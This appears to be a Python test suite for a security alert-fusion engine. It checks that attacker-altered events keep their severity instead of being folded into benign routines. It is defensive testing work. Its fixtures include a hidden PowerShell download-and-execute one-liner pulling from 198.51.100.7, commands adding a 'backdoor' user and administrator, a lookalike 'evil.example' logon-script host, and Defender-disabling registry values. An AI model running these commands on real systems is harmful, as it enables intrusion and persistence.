"""Every lowering, fold and duplicate skip WRITTEN IN CODE survives an attacker's edit of the
facts it trusts (review round 6, 2026-12-16).

test_fusion_catalogue_mutations.py guards the catalogue's lowering rules. The passes in code
(correlate.py, rules_process.py, rules_identity.py) had no such guard, and every review round
found another one an attacker could satisfy. Each class below takes one pass, shows its benign
shape IS lowered / folded / skipped (the control), then mutates what the pass trusts:

  appended        text added to the command;
  imitated        a name or path made to look like the benign one;
  pushed          the same thing on several hosts in one go (timing: one day is a push);
  same moment     a second, distinct event at the moment of the benign one;
  client field    a field the client sends (machine name) varied.

The mutated case must not be lowered, folded away or skipped: it may sit in a folded row only if
it is there at its own severity. Passes that cannot be judged this way are in NOT_MUTATED with
the reason; one is PARTIAL (routine-account-spread: one step, see its class). On 4aedf213, 15 of
the mutation cases failed. Synthetic hosts, users and paths only.
"""
import os
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from _engine import C as correlate  # noqa: E402
from services.fusion import schema  # noqa: E402
from test_fusion_routine_folds import EVTX, HAY, WIN, at, evtx, fuse, hay, host  # noqa: E402
from test_fusion_membership import DEF  # noqa: E402
from test_fusion_night_n1 import amc  # noqa: E402
from test_fusion_night_fix_b import event, hosts, row  # noqa: E402
from test_fusion_night_fix_b import at as at_h  # noqa: E402

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
PAYLOAD = "powershell.exe -nop -w hidden -c iex(iwr http://198.51.100.7/a)"

# Passes that lower, fold or skip but are not mutated here, and why.
NOT_MUTATED = {
    "correlate._group_simultaneous_detections": "folds the rules of one event into one row whose PARTS keep "
                                                "each rule's own severity (visible at its own severity)",
    "correlate._fold_fleet_bursts": "one row per push at its worst member's severity; each host's burst is a part",
    "correlate._lowered_rows": "makes rows (what a rule lowered stays listed); lowers nothing",
    "correlate._attach_duplicates": "lists the skipped copies of _lone_medium_detections; its inputs are tested here",
    "correlate._rejudge_bursts": "a burst follows its members' verdicts: the member lowerings are what is mutated "
                                 "(fleet-routine, routine-on-host here; the catalogue in its own guard)",
    "correlate._collapse_recurring_bursts": "keyed by the bursts' rule set and time of day; a burst that starts "
                                            "mid-way keeps its severity (_judge_routine)",
    "correlate._twin (identical command, same second, no PIDs)": "the same image, second and whole command with no "
                                                                "PID or record id to tell them apart: the same "
                                                                "content, listed as a duplicate",
    "correlate._console_of_detected (parent PID)": "DetectRaptor's Evtx rows carry no PIDs; the parent image the "
                                                   "source logged, the Windows conhost path and 5 s decide",
    "correlate._file_row_severity": "content-addressed: the name must BE the collected hash; fleet: the same path on "
                                    "most hosts written on 3+ days; no-execution-record: a run record restores it",
    "correlate._quiet_detections presence_only / recorded-not-run / rule-criticality": "absence of a run record "
                                                                                       "(any run record restores "
                                                                                       "the row) and the source "
                                                                                       "rule's own rating",
    "correlate._cross_host_findings one-file-counted-once": "each copy already has its own row",
    "correlate._identity_cross_host_findings years-apart": "history the attacker cannot rewrite",
    "correlate kerberos machine-account-ticket": "weak signs only (an empty KDC): how S4U and cached logons look; "
                                                 "the strong sign (lifetime) is never lowered",
    "correlate._driver_rows": "blocked vs loaded from the event ids, any load (CI id or Sysmon 6) wins (round 5)",
    "correlate sideload-shape / browser-native-helper": "structured paths, fixed in review rounds 4-5",
    "correlate._lower_for_baseline (title only)": "an older baseline or an analyst's verdict knows the title only, "
                                                  "by design; with row signatures, appended text breaks the match "
                                                  "(tested here)",
    "rules_process.os_name_tier winsxs/servicing": "folders only TrustedInstaller writes",
    "rules_process.os_name_tier nested Windows tree": "high where a user can write (_DROP_DIR); a vendor folder "
                                                      "under ProgramData counts as installer-owned (residual)",
    "rules_process.linux_exe_tier deleted system binary": "/usr, /bin, /opt, /lib are root's",
    "rules_process.lineage_tier parent-order-unknown": "no attacker input: the start times are missing",
    "rules_process listener loopback": "a socket fact: only this host can reach it",
    "rules_identity spray internet-background": "an address class with no successful logon",
    "rules_identity brute known-source": "the account's own earlier success from that source",
    "rules_identity organisation-egress / recurring": "3+ accounts over a week (round 5): dwell is its evidence",
    "rules_identity local-NTLM routine / type-9 habit": "time over days is the evidence; residual: dwell "
                                                        "looks like a habit",
    "story / identity confidence": "rank stories and identities; never lower, fold or hide a row",
    # Imitations a command line cannot tell apart (residual: only a file hash could).
    "fleet-routine / routine-on-host / recurring-maintenance (the routine's own object)":
        "a payload saved AT the routine's script path, under another user's profile at the same relative "
        "path, or under a name differing only by numbers IS the routine's object as the row records it",
    "_quiet_detections fleet (per-user profile path)": "the same relative path under any user's profile is "
                                                       "one per-user install",
}


def holding(g, eid):
    return [f for f in g.findings if eid in (f.entity_ids or [])]


def event_ids(g, word):
    return [e.id for e in g.by_type("event") if word in str((e.attrs or {}).get("details") or "")]


def ps(cmd, user="NT AUTHORITY\\SYSTEM"):
    return f"Cmdline: {cmd} ¦ Proc: {PS} ¦ User: {user}"


class Case(unittest.TestCase):
    def assertShown(self, g, eid, severity="high"):
        """The event sits in a row at `severity` that no routine fold or lowering took."""
        rows = holding(g, eid)
        self.assertTrue(rows, f"{eid} is in no row")
        ok = [f for f in rows if f.severity == severity and not f.lowered_by and not f.recurring]
        self.assertTrue(ok, [(f.severity, (f.lowered_by or {}).get("rule"), f.title) for f in rows])


# ------------------------------------------------------------------ folds of one host's routine
SVC = "Suspicious Service Path"


def svc(ts, path, rec, name="AgentUpdateSvc", h=1):
    return hay(SVC, ts, f"Svc: {name} ¦ Path: {path}", h=h, rec=rec, eid=7045, channel="System")


class MaintenanceFold(Case):
    """_fold_maintenance: one object, only numbers changing, for months -> one low row."""
    def rows(self):
        return [svc(f"2025-{m:02d}-03T03:15:00Z", f"C:\\Vendor\\{18900 + m * 7}-AgentUpdater.exe", m)
                for m in range(1, 11)]

    def test_control_an_updater_reinstalled_for_months_is_one_low_row(self):
        (f,) = [f for f in fuse({HAY: self.rows()}, window=WIN).findings if SVC in f.title]
        self.assertEqual(("low", "recurring-maintenance"), (f.severity, f.lowered_by["rule"]))

    def test_same_moment_a_second_service_beside_one_update_keeps_its_rating(self):
        rows = self.rows() + [svc("2025-05-03T03:15:20Z", r"C:\Users\Public\helper.exe", 99, name="WinHelper")]
        g = fuse({HAY: rows}, window=WIN)
        (eid,) = [e.id for e in g.by_type("event") if e.first_seen.startswith("2025-05")]
        self.assertShown(g, eid)

    def test_imitated_the_updater_name_in_a_user_folder_keeps_its_rating(self):
        rows = self.rows()
        rows[4] = svc("2025-05-03T03:15:00Z", r"C:\Users\Public\Vendor\18935-AgentUpdater.exe", 5)
        g = fuse({HAY: rows}, window=WIN)
        (eid,) = [e.id for e in g.by_type("event") if e.first_seen.startswith("2025-05")]
        self.assertShown(g, eid)


class DailyRoutineFold(Case):
    """_collapse_recurring (_fold_routines): the same rule at the same time every day -> one row."""
    BEN = r"powershell.exe -NoProfile -File C:\ProgramData\Agent\inventory.ps1"

    def rows(self):
        return [hay("Suspicious PowerShell Parameter Substring", at(d, 2), ps(self.BEN), rec=d) for d in range(1, 8)]

    def test_control_a_daily_task_is_one_recurring_row(self):
        fs = fuse({HAY: self.rows()}, window=WIN).findings
        self.assertEqual(1, len(fs))
        self.assertTrue(fs[0].recurring)

    def test_same_moment_a_payload_at_the_tasks_minute_is_not_folded_into_it(self):
        rows = self.rows() + [hay("Suspicious PowerShell Parameter Substring", at(3, 2, 0, 20), ps(PAYLOAD), rec=99)]
        g = fuse({HAY: rows}, window=WIN)
        (eid,) = [e.id for e in g.by_type("event") if e.first_seen.startswith(at(3, 2)[:10])]
        self.assertShown(g, eid)


class RoutineOnHost(Case):
    """routine_on_host: the same object on one host on 14+ days, at any time -> one row."""
    T = "Suspicious PowerShell Parameter Substring"
    BEN = r"powershell.exe -NoProfile -File C:\ProgramData\Agent\collect.ps1"

    def rows(self):
        return [hay(self.T, at(d, (d * 5) % 24), ps(self.BEN), rec=d) for d in range(1, 17)]

    def test_control_a_hosts_own_routine_is_one_row(self):
        fs = fuse({HAY: self.rows()}, window=WIN).findings
        self.assertEqual(1, len(fs), [f.title for f in fs])
        self.assertIn("recurring, 16 days", fs[0].title)

    def test_appended_a_payload_after_the_routines_command_is_its_own_row(self):
        rows = self.rows()
        rows[7] = hay(self.T, at(8, 16), ps(self.BEN + " ; " + PAYLOAD), rec=8)
        g = fuse({HAY: rows}, window=WIN)
        self.assertShown(g, event_ids(g, "iwr http")[0])

    def test_same_moment_a_payload_beside_one_run_is_not_folded_into_it(self):
        rows = self.rows() + [hay(self.T, at(8, 16, 0, 20), ps(PAYLOAD), rec=99)]
        g = fuse({HAY: rows}, window=WIN)
        (eid,) = [e.id for e in g.by_type("event") if e.first_seen.startswith(at(8)[:10])]
        self.assertShown(g, eid)


# ------------------------------------------------------------------ the fleet routine
class FleetRoutine(Case):
    """fleet_routine: the same detection about the same object on most of 12 hosts on 3 days."""
    T = "Suspicious PowerShell Parameter Substring"
    BEN = r"powershell.exe -NoProfile -File C:\ProgramData\Agent\inventory.ps1"

    def rows(self, days=(1, 2, 3), hour=lambda h, d: 2 + (h * 7 + d * 5) % 20):
        return [hay(self.T, at(d, hour(h, d)), ps(self.BEN), h=h, rec=h * 100 + d)
                for h in range(1, 13) for d in days]

    def ws01(self, g):
        return [f for f in g.findings if "WS01" in f.title]

    def test_control_the_fleet_routine_is_lowered(self):
        fs = self.ws01(fuse({HAY: self.rows()}, window=WIN))
        self.assertTrue(fs)
        self.assertEqual({"fleet-routine"}, {(f.lowered_by or {}).get("rule") for f in fs})

    def test_pushed_on_one_day_to_every_host_keeps_its_rating(self):
        fs = self.ws01(fuse({HAY: self.rows(days=(1,))}, window=WIN))
        self.assertEqual({("high", None)}, {(f.severity, (f.lowered_by or {}).get("rule")) for f in fs})

    def test_appended_a_payload_on_one_host_keeps_its_rating(self):
        rows = self.rows() + [hay(self.T, at(5, 12), ps(self.BEN + " ; " + PAYLOAD), h=1, rec=999)]
        g = fuse({HAY: rows}, window=WIN)
        self.assertShown(g, event_ids(g, "iwr http")[0])

    def test_imitated_with_another_quoted_value_keeps_its_rating(self):
        add = 'net.exe localgroup administrators "{}" /add'
        rows = [hay(self.T, at(d, 3), ps(add.format("helpdesk")), h=h, rec=h * 100 + d)
                for h in range(1, 13) for d in (1, 2, 3)]
        rows.append(hay(self.T, at(5, 12), ps(add.format("backdoor")), h=1, rec=999))
        g = fuse({HAY: rows}, window=WIN)
        self.assertShown(g, event_ids(g, "backdoor")[0])

    def test_same_moment_a_payload_beside_the_routines_run_keeps_its_rating(self):
        rows = self.rows() + [hay(self.T, at(2, 2 + (7 + 10) % 20, 0, 20), ps(PAYLOAD), h=1, rec=999)]
        g = fuse({HAY: rows}, window=WIN)
        (eid,) = [e.id for e in g.by_type("event") if "C.1:" in e.id and e.first_seen.startswith(at(2)[:10])]
        self.assertShown(g, eid)


# ------------------------------------------------------------------ duplicates of a shown record
def dr_5007(rule, ts, value):
    return {"EventTime": ts, "Computer": "WS01", "Channel": DEF, "EventID": 5007, "Detection": {"Name": rule},
            "EventData": {"New Value": value}, "Message": "Antimalware configuration changed. New value: " + value,
            **host(1)}


EXCL = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Temp = 0x0"
RTP = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring = 0x1"


class SameMomentCopy(Case):
    """_lone_medium_detections: a medium with no Windows id, the only shown event of its kind on the
    host at that moment, is that event (listed in duplicate_ids, no row of its own)."""
    def g(self, value):
        return fuse({HAY: [hay("Windows Defender Exclusions Added", at(1, 10), f"New Value: {EXCL}",
                               eid=5007, channel=DEF)],
                     EVTX: [dr_5007("T1562.001-Defender Configuration Changed", at(1, 10)[:19] + "Z", value)]},
                    window=WIN)

    def dr_event(self, g):
        (e,) = [e for e in g.by_type("event") if (e.attrs or {}).get("record_key")]
        return e.id

    def test_control_the_same_change_seen_by_two_detectors_is_one_row(self):
        g = self.g(EXCL)
        self.assertEqual([[self.dr_event(g)]], [f.duplicate_ids for f in g.findings])

    def test_same_moment_another_change_in_that_second_gets_its_own_row(self):
        g = self.g(RTP)
        self.assertShown(g, self.dr_event(g), "medium")


NET = r"C:\Windows\System32\net.exe"
CON = r"C:\Windows\System32\conhost.exe"
DISC = "T1087-Account Discovery"


class ConsoleHostCopy(Case):
    """_console_of_detected: conhost.exe started by a detected process within 5 s is that start."""
    def g(self, con):
        return fuse({EVTX: [evtx(DISC, at(1, 10)[:19] + "Z", f'{NET} group "domain admins" /domain'),
                            evtx(DISC, at(1, 10, 0, 1)[:19] + "Z", rf"{con} 0xffffffff -ForceV1", parent=NET,
                                 proc=con)]}, window=WIN)

    def test_control_the_console_host_of_a_detected_start_is_its_copy(self):
        g = self.g(CON)
        (f,) = g.findings
        self.assertEqual(1, len(f.duplicate_ids))

    def test_imitated_a_program_named_conhost_in_a_user_folder_is_its_own_detection(self):
        g = self.g(r"C:\Users\Public\conhost.exe")
        (eid,) = [e.id for e in g.by_type("event") if "Public" in str(e.attrs.get("ev_proc"))]
        self.assertShown(g, eid, "medium")


class ProcessTwins(Case):
    """_twin: one process start seen by two detectors is one row."""
    def test_same_moment_another_command_of_the_same_image_is_its_own_row(self):
        g = fuse({HAY: [hay("Suspicious Group Discovery", at(1, 10), f'Cmdline: {NET} group "domain admins" /domain '
                                                                     f'¦ Proc: {NET}', eid=4688, channel="Security")],
                  EVTX: [evtx(DISC, at(1, 10)[:19] + "Z", f"{NET} user backdoor P@ss1 /add")]}, window=WIN)
        (eid,) = [e.id for e in g.by_type("event") if "backdoor" in str(e.attrs.get("details"))]
        self.assertShown(g, eid, "medium")


# ------------------------------------------------------------------ step-downs in code
class LogonScript(Case):
    """_logon_script: the domain's NETLOGON script on many hosts from the start of their logs."""
    def g(self, odd=None):
        g = schema.FusionGraph(case_id="c")
        g.upsert(schema.Entity(id="asset:endpoint:dc01", type="asset", label="DC01",
                               attrs={"_assets": ["asset:endpoint:dc01"], "role": "domain controller"}))
        hs = hosts(g, 6)
        g.upsert(schema.Entity(id="account:domain:lab\\carol", type="account", label="lab\\carol",
                               attrs={"_assets": hs, "user": "carol"}))
        ids = []
        for i, h in enumerate(hs):
            g.relate(schema.Relationship("account:domain:lab\\carol", h, "authenticated", ts=at_h(),
                                         attrs={"logon_type": "2", "event_id": 4624}))
            for d in range(3):
                cmd = odd if (odd and i == 0 and d == 1) else 'cmd.exe /c "\\\\dc01\\netlogon\\map.bat"'
                e = event(g, f"ev{i}-{d}", h, at_h(days=d, hours=1 + i), title="Uncommon Userinit Child Process",
                          channel="Security", ev_cmdline=cmd)
                row(g, e)
                ids.append(e.id)
        correlate._logon_script(g, {})
        return {i: holding(g, i)[0] for i in ids}          # the step makes new rows: the ones from before are not changed

    def test_control_the_domains_logon_script_is_lowered(self):
        self.assertEqual({"medium"}, {f.severity for f in self.g().values()})

    def test_appended_a_command_after_the_script_keeps_its_rating(self):
        f = self.g('cmd.exe /c "\\\\dc01\\netlogon\\map.bat" & net user x P@ss1 /add')["ev0-1"]
        self.assertEqual(("high", None), (f.severity, f.lowered_by))

    def test_imitated_from_another_server_keeps_its_rating(self):
        f = self.g('cmd.exe /c "\\\\dc01.evil.example\\netlogon\\map.bat"')["ev0-1"]
        self.assertEqual(("high", None), (f.severity, f.lowered_by))

    def test_appended_an_argument_to_the_script_keeps_its_rating(self):
        f = self.g('cmd.exe /c "\\\\dc01\\netlogon\\map.bat" \\\\198.51.100.7\\x')["ev0-1"]
        self.assertEqual(("high", None), (f.severity, f.lowered_by))


class EgressLogons(Case):
    """_egress_logons: a logon detection from the organisation's own egress follows that verdict."""
    def g(self):
        from test_fusion_rules_identity import WIN as LOGONS, win, graph
        g = graph({LOGONS: [win(u, "SRV1", 4624, 3, ip="203.0.113.50", ws=f"LAP{u}", at=d * 4 * 24 * 60)
                            for d, u in enumerate(("alice", "bob", "carol"))]})
        return g, "asset:endpoint:C.SRV1"

    def smb(self, g, h, n, *ips, eid=4624):
        evs = [event(g, f"smb{n}{i}", h, at_h(), title="External Remote SMB Logon from Public IP", eid_num=eid,
                     details=f"Type: 3 ¦ TgtUser: alice ¦ SrcIP: {ip} ¦ LID: {i}") for i, ip in enumerate(ips)]
        f = row(g, evs[0])
        f.entity_ids = [e.id for e in evs]
        return f

    def test_control_a_logon_from_the_egress_is_stepped_down(self):
        g, h = self.g()
        f = self.smb(g, h, 1, "203.0.113.50")
        correlate._egress_logons(g, {})
        (f,) = holding(g, f.entity_ids[0])
        self.assertEqual("organisation-egress", (f.lowered_by or {}).get("rule"))

    def test_same_moment_a_logon_from_another_address_in_the_row_keeps_its_rating(self):
        g, h = self.g()
        f = self.smb(g, h, 2, "203.0.113.50", "198.51.100.77")
        correlate._egress_logons(g, {})
        (f,) = holding(g, f.entity_ids[0])
        self.assertEqual(("high", None), (f.severity, f.lowered_by))


class DriverBlocked(Case):
    """_driver_rows: the SIGMA rows of a blocked driver step down to the driver row's medium."""
    def test_same_moment_a_load_of_the_same_driver_keeps_them_high(self):
        from test_fusion_night_n1 import REVOKED, ci
        load = hay("Driver Load", at(1, 9, 5), r"Driver: C:\Windows\System32\drivers\vulndiag64.sys ¦ Signed: true",
                   eid=6, rec=9)
        g = fuse({HAY: [ci("CodeIntegrity - Blocked Driver Load With Revoked Certificate", REVOKED, 3023, 1), load]},
                 window=WIN)
        fs = [f for f in g.findings if "CodeIntegrity" in f.title]
        self.assertEqual({("high", None)}, {(f.severity, (f.lowered_by or {}).get("rule")) for f in fs})


# ------------------------------------------------------------------ files the rules named
class QuietFleetFile(Case):
    """_quiet_detections fleet: the same file under the same rule on most hosts on several days
    -> one row, lowered one step."""
    RULE = "Remote Admin Tool"

    def rows(self):
        return [amc(self.RULE, "High", r"c:\program files\vendor\agent.exe", h=h, day=d)
                for h in range(1, 13) for d in (1, 2, 3)]

    def test_control_the_fleet_program_is_one_lowered_row(self):
        g = fuse({"DetectRaptor.Windows.Detection.Amcache": self.rows()}, window=WIN)
        (f,) = [f for f in g.findings if self.RULE in f.title]
        self.assertEqual("fleet-routine", f.lowered_by["rule"])

    def test_imitated_the_fleet_programs_name_in_a_user_folder_keeps_its_rating(self):
        rows = self.rows() + [amc(self.RULE, "High", r"c:\users\public\agent.exe", h=1, day=2)]
        g = fuse({"DetectRaptor.Windows.Detection.Amcache": rows}, window=WIN)
        (eid,) = [e.id for e in g.by_type("event") if "public" in str(e.attrs.get("path")).lower()]
        rows_ = holding(g, eid)
        self.assertTrue(rows_)
        self.assertFalse([f for f in rows_ if (f.lowered_by or {}).get("rule") == "fleet-routine"],
                         [(f.severity, f.title) for f in rows_])


# ------------------------------------------------------------------ memory: a JIT program's name
class JitProgramName(Case):
    """_injection_strength: a program that compiles code at run time with a generic rule is weak (medium)."""
    def data(self, exe):
        from test_fusion_c2_indicators import _malfind, _proc
        return {"Windows.System.Pslist": [_proc(2040, "OUTLOOK.EXE", exe)],
                "Windows.Detection.Malfind": [_malfind(2040, "OUTLOOK.EXE", "shellcode_get_eip")]}

    def sev(self, exe):
        from test_fusion_c2_indicators import _about, _fuse
        (f,) = _about(_fuse(self.data(exe)), 2040)
        return f.severity, (f.lowered_by or {}).get("rule")

    def test_control_office_at_its_install_path_is_medium(self):
        self.assertEqual(("medium", "jit-runtime-memory"), self.sev(r"C:\Program Files\Office\OUTLOOK.EXE"))

    def test_imitated_office_named_program_in_a_user_folder_keeps_its_rating(self):
        self.assertEqual(("high", None), self.sev(r"C:\Users\Public\OUTLOOK.EXE"))


# ------------------------------------------------------------------ process rules (counts of hosts)
def _fuse_procs(collected):
    from test_fusion_rules_process import _fuse
    return _fuse(collected)


class LinuxTmpFleet(Case):
    """rules_process M7: the same /tmp path on 3+ hosts is a deployed tool (medium)."""
    def rows(self, days):
        return [{"Pid": 4100 + i, "Ppid": 1, "Name": "agent", "Exe": f"/tmp/scan_{i}{i}/agent",
                 "CommandLine": "agent", "StartTime": at(days[i], 3), "_client_id": f"C.L{i}",
                 "_hostname": f"lx{i}"} for i in range(3)]

    def test_control_the_same_path_on_three_hosts_on_several_days_is_medium(self):
        fs = [f for f in _fuse_procs({"Linux.Sys.Pslist": self.rows((1, 2, 3))}) if "temporary folder" in f.title]
        self.assertEqual({"medium"}, {f.severity for f in fs})

    def test_pushed_to_three_hosts_at_once_keeps_its_rating(self):
        fs = [f for f in _fuse_procs({"Linux.Sys.Pslist": self.rows((1, 1, 1))}) if "temporary folder" in f.title]
        self.assertEqual({("high", None)}, {(f.severity, (f.lowered_by or {}).get("rule")) for f in fs})


class LinuxAppImage(Case):
    """rules_process M7: a program in an AppImage's own /tmp/.mount_* is medium."""
    def row(self, pid, ppid, exe):
        return {"Pid": pid, "Ppid": ppid, "Name": exe.rsplit("/", 1)[1], "Exe": exe, "CommandLine": exe,
                "StartTime": at(1, 3), "_client_id": "C.L1", "_hostname": "lx1"}

    def test_control_an_app_started_by_its_appimage_is_medium(self):
        rows = [self.row(4000, 1, "/home/u/Applications/Editor-2.1.AppImage"),
                self.row(4001, 4000, "/tmp/.mount_EditorAb12Cd/usr/bin/editor")]
        (f,) = [f for f in _fuse_procs({"Linux.Sys.Pslist": rows}) if "AppImage" in f.title]
        self.assertEqual("medium", f.severity)

    def test_imitated_a_folder_named_like_a_mount_keeps_its_rating(self):
        for rows in ([self.row(4001, 1, "/tmp/.mount_x/kworker")],
                     [self.row(4000, 1, "/tmp/.mount_x/loader"), self.row(4001, 4000, "/tmp/.mount_x/kworker")]):
            fs = [f for f in _fuse_procs({"Linux.Sys.Pslist": rows}) if "/tmp/.mount_x/kworker" in f.title]
            self.assertEqual({("high", None)}, {(f.severity, (f.lowered_by or {}).get("rule")) for f in fs})


class LolbinCommonDestination(Case):
    """rules_process M8: the same program to the same address on 3+ hosts is a shared service (low)."""
    def data(self, days):
        from test_fusion_c2_indicators import NET as NETSTAT, _proc, _sock
        d = {"Windows.System.Pslist": [], NETSTAT: []}
        for h, day in zip((1, 2, 3), days):
            d["Windows.System.Pslist"].append(_proc(4100, "rundll32.exe", r"C:\Windows\System32\rundll32.exe",
                                                    host=h, ct=at(day, 3)))
            d[NETSTAT].append(_sock(4100, "rundll32.exe", "198.51.100.9", host=h))
        return d

    def rows(self, days):
        return [f for f in _fuse_procs(self.data(days)) if "holds an outbound" in f.title]

    def test_control_three_hosts_on_several_days_is_low(self):
        self.assertEqual({"low"}, {f.severity for f in self.rows((1, 2, 3))})

    def test_pushed_to_three_hosts_at_once_keeps_its_rating(self):
        self.assertEqual({("medium", None)}, {(f.severity, (f.lowered_by or {}).get("rule")) for f in self.rows((1, 1, 1))})


class ListenerFleet(Case):
    """rules_process M10: the same listener in a user folder on 3+ hosts is a deployed tool (low)."""
    def data(self, days):
        from test_fusion_c2_indicators import NET as NETSTAT, _proc, _sock
        d = {"Windows.System.Pslist": [], NETSTAT: []}
        for h, day in zip((1, 2, 3), days):
            d["Windows.System.Pslist"].append(_proc(5200, "agent.exe", r"C:\Users\Public\agent.exe", host=h,
                                                    ct=at(day, 3)))
            d[NETSTAT].append(_sock(5200, "agent.exe", "0.0.0.0", status="LISTEN", lport=4444, rport=0,
                                    laddr="0.0.0.0", host=h))
        return d

    def rows(self, days):
        return [f for f in _fuse_procs(self.data(days)) if "listens on" in f.title]

    def test_control_three_hosts_on_several_days_is_low(self):
        self.assertEqual({"low"}, {f.severity for f in self.rows((1, 2, 3))})

    def test_pushed_to_three_hosts_at_once_keeps_its_rating(self):
        self.assertEqual({("medium", None)}, {(f.severity, (f.lowered_by or {}).get("rule")) for f in self.rows((1, 1, 1))})


class RemoteAccessFromUserFolders(Case):
    """_remote_access_tools: run from user folders on hub_min_hosts+ hosts is the support practice (medium)."""
    def rows(self, days):
        g = schema.FusionGraph(case_id="c")
        for i, h in enumerate(hosts(g, 8)[:6]):
            event(g, f"q{i}", h, at_h(days=days[i]), flags=(), artifact="DetectRaptor.Windows.Detection.Prefetch",
                  detection="RMM - ToolQ", path=f"c:\\users\\u{i}\\downloads\\toolq.exe")
        correlate._remote_access_tools(g, {"control_flags": ["--control"], "recent_days": 30, "fleet_hosts": 3})
        return [f for f in g.findings if "ToolQ" in f.title]

    def test_control_six_hosts_on_several_days_is_medium(self):
        self.assertEqual({"medium"}, {f.severity for f in self.rows((1, 2, 3, 4, 5, 6))})

    def test_pushed_to_six_hosts_at_once_keeps_its_rating(self):
        self.assertEqual({("high", None)}, {(f.severity, (f.lowered_by or {}).get("rule")) for f in self.rows((3,) * 6)})


# ------------------------------------------------------------------ identity
class RoutineAccountSpread(Case):
    """routine_account_spread: an account on several hosts for 30+ days with 20+ observations is low."""
    def fs(self, first_rdp_to_a_server):
        from test_routine_account_spread import logon, spread_findings
        rows = [logon("alice.adm", h, d) for d in range(0, 60, 3) for h in ("SRV1", "SRV2")]
        for d in range(50):                     # SRV3 is server-like: five accounts map a drive on it daily
            rows += [dict(logon(u, "SRV3", d), LogonType=3) for u in ("u1", "u2", "u3", "u4", "u5")]
        if first_rdp_to_a_server:
            rows.append(logon("alice.adm", "SRV3", 45))
        return [f for t, f in spread_findings(rows).items() if "alice.adm" in t]

    def test_control_an_admins_own_servers_for_months_is_low(self):
        (f,) = self.fs(False)
        self.assertEqual(("low", "routine-account-spread"), (f.severity, f.lowered_by["rule"]))

    def test_imitated_history_lowers_a_first_rdp_to_a_new_server_one_step_only(self):
        # PARTIAL: the history is the account's, not the attacker's to fake; whose hands it is in
        # is unknown, so one step and the first-use sentence stays (12 admin rows on a real case).
        (f,) = self.fs(True)
        self.assertEqual(("medium", "high"), (f.severity, f.lowered_by["from"]))
        self.assertIn("for the first time", f.summary)
        self.assertIn("stolen credentials", f.summary)


class SprayRelay(Case):
    """rules_identity spray: a source with 3+ accounts' logons before the spray is a gateway (lowered)."""
    def f(self, ws, history=False):
        from test_fusion_rules_identity import WIN as LOGONS, found, graph, win
        rows = [win(f"u{i}", "DC1", 4625, 3, ip="10.9.9.9", ws=ws(i), at=i) for i in range(6)]
        if history:
            rows += [win(f"u{i}", "DC1", 4624, 3, ip="10.9.9.9", ws=ws(i), at=-3 * 24 * 60 + i) for i in range(4)]
        (f,) = found(graph({LOGONS: rows}), "Failed logons for 6 accounts from 10.9.9.9")
        return f

    def test_control_a_gateway_with_a_history_is_lowered(self):
        self.assertTrue(self.f(lambda i: f"PC{i}", history=True).lowered_by)

    def test_client_field_varied_machine_names_do_not_lower_a_spray(self):
        f = self.f(lambda i: f"PC{i}")
        self.assertEqual(("medium", None), (f.severity, f.lowered_by))


# ------------------------------------------------------------------ baseline
class BaselineSignature(Case):
    """_lower_for_baseline: a SIGMA row the clean baseline saw about the same object goes low."""
    T = "Suspicious PowerShell Parameter Substring"
    BEN = r"powershell.exe -NoProfile -File C:\ProgramData\Agent\inventory.ps1"

    def rows(self, cmd):
        clean = fuse({HAY: [hay(self.T, at(1, 3), ps(self.BEN))]})
        base = correlate.baseline_fingerprint(clean)
        from services.fusion.mappers import map_agentic
        ents, rels = map_agentic({HAY: [hay(self.T, at(5, 3), ps(cmd), rec=7, level="medium")]}, run_id="r2")
        g = correlate.assemble("c", [(ents, rels)], ["r2"], min_severity="medium", window=WIN, baseline=base)
        (e,) = [e.id for e in g.by_type("event")]
        return {(f.severity, (f.lowered_by or {}).get("rule")) for f in holding(g, e)}

    def test_control_the_same_command_as_the_clean_baseline_is_low(self):
        self.assertEqual({("low", "baseline")}, self.rows(self.BEN))

    def test_appended_a_command_keeps_its_rating(self):
        self.assertEqual({("medium", None)}, self.rows(self.BEN + " ; net.exe user helpdesk2 P@ss1 /add"))


class Listed(unittest.TestCase):
    def test_every_pass_not_mutated_says_why(self):
        self.assertTrue(all(len(v) > 20 for v in NOT_MUTATED.values()))


if __name__ == "__main__":
    unittest.main()
